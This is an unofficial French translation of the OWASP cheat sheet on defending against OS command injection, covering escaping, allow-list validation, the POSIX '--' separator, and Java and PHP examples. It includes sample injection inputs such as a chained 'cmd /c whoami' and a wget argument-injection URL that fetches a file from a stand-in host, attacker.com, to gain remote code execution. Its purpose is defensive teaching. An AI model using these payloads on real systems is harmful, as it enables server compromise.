# Défense contre l'injection de commandes système

## Introduction

L'injection de commandes (ou OS Command Injection) survient quand un logiciel construit une commande système à partir d'une entrée extérieure sans neutraliser correctement les éléments spéciaux qui peuvent modifier la commande prévue.

Par exemple, si la valeur fournie est :

``` shell
calc
```

et qu'on la tape dans une invite de commandes Windows, l'application *Calculatrice* s'affiche.

Mais si la valeur a été altérée et devient :

``` shell
calc & echo "test"
```

son exécution change le sens de la valeur prévue au départ.

L'application *Calculatrice* et la valeur *test* s'affichent alors toutes les deux :

Le problème s'aggrave si le processus compromis ne respecte pas le moindre privilège : les commandes de l'attaquant s'exécutent alors avec des droits système spéciaux, ce qui augmente les dégâts.

### Injection d'arguments

Toute injection de commandes système est aussi une injection d'arguments. Dans ce type d'attaque, l'entrée utilisateur est passée en argument d'une commande précise.

Par exemple, si l'entrée passe par une fonction qui échappe certains caractères comme `&`, `|`, `;`, etc.

```php

system("curl " . escape($url));
```

ce qui empêche l'attaquant de lancer d'autres commandes.

Mais si la chaîne contrôlée par l'attaquant contient un argument supplémentaire de la commande `curl` :

```php

system("curl " . escape("--help"))
```

L'exécution de ce code affiche alors la sortie de `curl --help`.

Selon la commande utilisée, une injection d'arguments peut aller de la **divulgation d'informations** à la **prise de contrôle du serveur par exécution de code à distance**.

## Défenses principales

### Défense 1 : éviter d'appeler directement des commandes système

La première défense est de ne pas appeler directement de commandes système. Les fonctions intégrées des bibliothèques sont une très bonne alternative : on ne peut pas les détourner vers d'autres tâches que celles prévues.

Par exemple, utilisez `mkdir()` au lieu de `system("mkdir /dir_name")`.

Si votre langage propose des bibliothèques ou des API pour cela, c'est la méthode à préférer.

### Défense 2 : échapper les valeurs ajoutées aux commandes, selon le système

**À FAIRE : à compléter.**

Pour des exemples, voir [escapeshellarg()](https://www.php.net/manual/en/function.escapeshellarg.php) en PHP.

`escapeshellarg()` entoure l'entrée de guillemets simples. Si l'entrée malformée est par exemple `& echo "hello"`, le résultat sera `calc '& echo "hello"'`, interprété comme un seul argument de la commande `calc`.

`escapeshellarg()` empêche l'injection de commandes, mais un attaquant peut quand même passer un argument à la commande.

### Défense 3 : paramétrage et validation des entrées

Si l'appel à une commande système contenant une entrée utilisateur est inévitable, utilisez ces deux couches de défense :

#### Couche 1

**Paramétrage :** si possible, utilisez des mécanismes structurés qui séparent automatiquement données et commande, et qui gèrent les guillemets et l'encodage.

#### Couche 2

**Validation des entrées :** validez à la fois la commande et ses arguments, avec des degrés différents :

- Les **commandes** utilisées doivent être vérifiées par rapport à une liste de commandes autorisées.
- Les **arguments** de ces commandes doivent être validés de l'une de ces façons :
    - **Validation positive, ou par liste d'autorisation** : les arguments permis sont définis explicitement.
    - **Expression régulière d'autorisation** : la liste des caractères permis et la longueur maximale sont définies. Les métacaractères de la `Note A` et les espaces ne doivent pas en faire partie. Par exemple, l'expression suivante n'autorise que des minuscules et des chiffres, sans métacaractère, et limite la longueur à 3 à 10 caractères : `^[a-z0-9]{3,10}$`
- Selon la **règle 10** de [POSIX](https://pubs.opengroup.org/onlinepubs/9699919799/basedefs/V1_chap12.html), *le premier argument -- qui n'est pas un argument d'option doit être accepté comme un séparateur marquant la fin des options. Les arguments suivants doivent être traités comme des opérandes, même s'ils commencent par le caractère '-'.* Par exemple, `curl -- $url` empêche une injection d'arguments même si `$url` est malformée et contient un argument supplémentaire.

**Note A :**

```text
& |  ; $ > < ` \ ! ' " ( )
```

## Défenses supplémentaires

En plus des défenses principales, du paramétrage et de la validation, nous conseillons d'adopter toutes celles-ci, pour une défense en profondeur.

Ces défenses sont :

- Les applications doivent tourner avec les privilèges minimaux nécessaires à leurs tâches.
- Si possible, créez des comptes isolés, aux droits limités, réservés à une seule tâche.

## Exemples de code

### Java

En Java, utilisez [ProcessBuilder](https://docs.oracle.com/javase/8/docs/api/java/lang/ProcessBuilder.html), avec la commande séparée de ses arguments.

*Note sur le comportement de la méthode Java `Runtime.exec` :*

Beaucoup de sites affirment que `Runtime.exec` en Java est identique à la fonction system de `C`. C'est faux. Les deux permettent de lancer un nouveau programme ou processus.

Mais la fonction system de `C` passe ses arguments au shell (`/bin/sh`) pour qu'il les analyse, alors que `Runtime.exec` découpe la chaîne en un tableau de mots, puis exécute le premier avec les autres comme paramètres.

**`Runtime.exec` n'appelle à aucun moment le shell et ne gère pas ses métacaractères**.

La grande différence est que la plupart des fonctions du shell exploitables par un attaquant (enchaîner des commandes avec `&`, `&&`, `|`, `||`, etc., rediriger les entrées et sorties) finiraient comme un simple paramètre de la première commande, ce qui provoquerait sans doute une erreur de syntaxe ou un rejet comme paramètre invalide.

*Code pour tester la note ci-dessus :*

``` java
String[] specialChars = new String[]{"&", "&&", "|", "||"};
String payload = "cmd /c whoami";
String cmdTemplate = "java -version %s " + payload;
String cmd;
Process p;
int returnCode;
for (String specialChar : specialChars) {
    cmd = String.format(cmdTemplate, specialChar);
    System.out.printf("#### TEST CMD: %s\n", cmd);
    p = Runtime.getRuntime().exec(cmd);
    returnCode = p.waitFor();
    System.out.printf("RC    : %s\n", returnCode);
    System.out.printf("OUT   :\n%s\n", IOUtils.toString(p.getInputStream(),
                      "utf-8"));
    System.out.printf("ERROR :\n%s\n", IOUtils.toString(p.getErrorStream(),
                      "utf-8"));
}
System.out.printf("#### TEST PAYLOAD ONLY: %s\n", payload);
p = Runtime.getRuntime().exec(payload);
returnCode = p.waitFor();
System.out.printf("RC    : %s\n", returnCode);
System.out.printf("OUT   :\n%s\n", IOUtils.toString(p.getInputStream(),
                  "utf-8"));
System.out.printf("ERROR :\n%s\n", IOUtils.toString(p.getErrorStream(),
                  "utf-8"));
```

*Résultat du test :*

```text
##### TEST CMD: java -version & cmd /c whoami
RC    : 0
OUT   :

ERROR :
java version "1.8.0_31"

##### TEST CMD: java -version && cmd /c whoami
RC    : 0
OUT   :

ERROR :
java version "1.8.0_31"

##### TEST CMD: java -version | cmd /c whoami
RC    : 0
OUT   :

ERROR :
java version "1.8.0_31"

##### TEST CMD: java -version || cmd /c whoami
RC    : 0
OUT   :

ERROR :
java version "1.8.0_31"

##### TEST PAYLOAD ONLY: cmd /c whoami
RC    : 0
OUT   :
mydomain\simpleuser

ERROR :
```

*Usage incorrect :*

```java
ProcessBuilder b = new ProcessBuilder("C:\DoStuff.exe -arg1 -arg2");
```

Dans cet exemple, la commande et ses arguments sont passés dans une seule chaîne : il est facile de la manipuler et d'y injecter des chaînes malveillantes.

*Usage correct :*

Cet exemple lance un processus avec un répertoire de travail modifié. La commande et chaque argument sont passés séparément. Chaque élément est donc facile à valider, et le risque d'insertion malveillante diminue.

``` java
ProcessBuilder pb = new ProcessBuilder("TrustedCmd", "TrustedArg1", "TrustedArg2");

Map<String, String> env = pb.environment();

pb.directory(new File("TrustedDir"));

Process p = pb.start();
```

### .Net

Voir les détails dans la fiche [DotNet Security Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/DotNet_Security_Cheat_Sheet.html#os-injection)

### PHP

PHP propose deux fonctions quand il faut passer une entrée utilisateur à un shell : `escapeshellarg()` et `escapeshellcmd()`.

`escapeshellarg()` : garantit que l'utilisateur ne passe qu'un seul paramètre à la commande, sans pouvoir en ajouter d'autres ni exécuter une autre commande.

`escapeshellcmd()` : garantit que l'utilisateur n'exécute que la commande prévue ; il peut passer autant de paramètres qu'il veut, mais pas lancer d'autres commandes.

Pour une entrée utilisateur, préférez toujours `escapeshellarg()` à `escapeshellcmd()`.

Prenons par exemple ce code qui utilise `wget` avec `escapeshellcmd()` :

```php
$url = $_GET['url'];
$command = 'wget --directory-prefix=..\temp ' . $url;
system(escapeshellcmd($command));
```

Si l'utilisateur fournit :

```text
http://victim.com/download.php?url=--directory-prefix=. http://attacker.com/malicious.php
```

`escapeshellcmd()` laisse passer ce paramètre supplémentaire. L'attaquant peut donc remplacer l'option `--directory-prefix` d'origine, enregistrer le fichier dans le dossier courant, puis obtenir l'exécution de commandes à distance sur le serveur.

La solution sûre est d'utiliser `escapeshellarg()`, pour que l'URL soit traitée comme un seul argument :

```php
$url = $_GET['url'];
$command = 'wget --directory-prefix=..\temp ' . escapeshellarg($url);
system($command);
```

L'entrée malveillante devient alors :

```text
wget --directory-prefix=..\temp '--directory-prefix=. http://attacker.com/malicious.php'
```

Ici, le second `--directory-prefix` fait partie de la chaîne entre guillemets et n'est pas une vraie option : l'attaque échoue.

Suivez en plus ces recommandations :  

- **Écrivez la commande en dur** : ne laissez jamais l'utilisateur choisir l'exécutable à lancer.  
- **Écrivez les options en dur** : les options nécessaires (par exemple `--directory-prefix`) doivent se trouver dans le code, pas dans l'entrée utilisateur.  
- **Validez et restreignez l'entrée autant que possible** : règles strictes, listes d'autorisation et contrôles de format réduisent la surface d'attaque.

## Articles liés

### Description de l'injection de commandes

- OWASP : [injection de commandes](https://owasp.org/www-community/attacks/Command_Injection).

### Comment éviter ces vulnérabilités

- Programmation en C : [n'appelez pas system()](https://wiki.sei.cmu.edu/confluence/pages/viewpage.action?pageId=87152177).

### Comment relire le code

- OWASP : [revue de code pour l'injection de commandes système](https://wiki.owasp.org/index.php/Reviewing_Code_for_OS_Injection).

### Comment tester

- Article de l'[OWASP Testing Guide](https://owasp.org/www-project-web-security-testing-guide/) sur le [test de l'injection de commandes](https://owasp.org/www-project-web-security-testing-guide/stable/4-Web_Application_Security_Testing/07-Input_Validation_Testing/12-Testing_for_Command_Injection.html).

### Références externes

- [CWE Entry 77 on Command Injection](https://cwe.mitre.org/data/definitions/77.html).

---

- Source : [OWASP Cheat Sheet Series, OS Command Injection Defense](https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html)
- Auteurs : contributeurs de l'OWASP Cheat Sheet Series
- Licence : [CC BY-SA 4.0](https://creativecommons.org/licenses/by-sa/4.0/)
- Modifications : images retirées, liens relatifs réécrits, texte traduit automatiquement en français. Traduction non officielle, partagée sous la même licence.
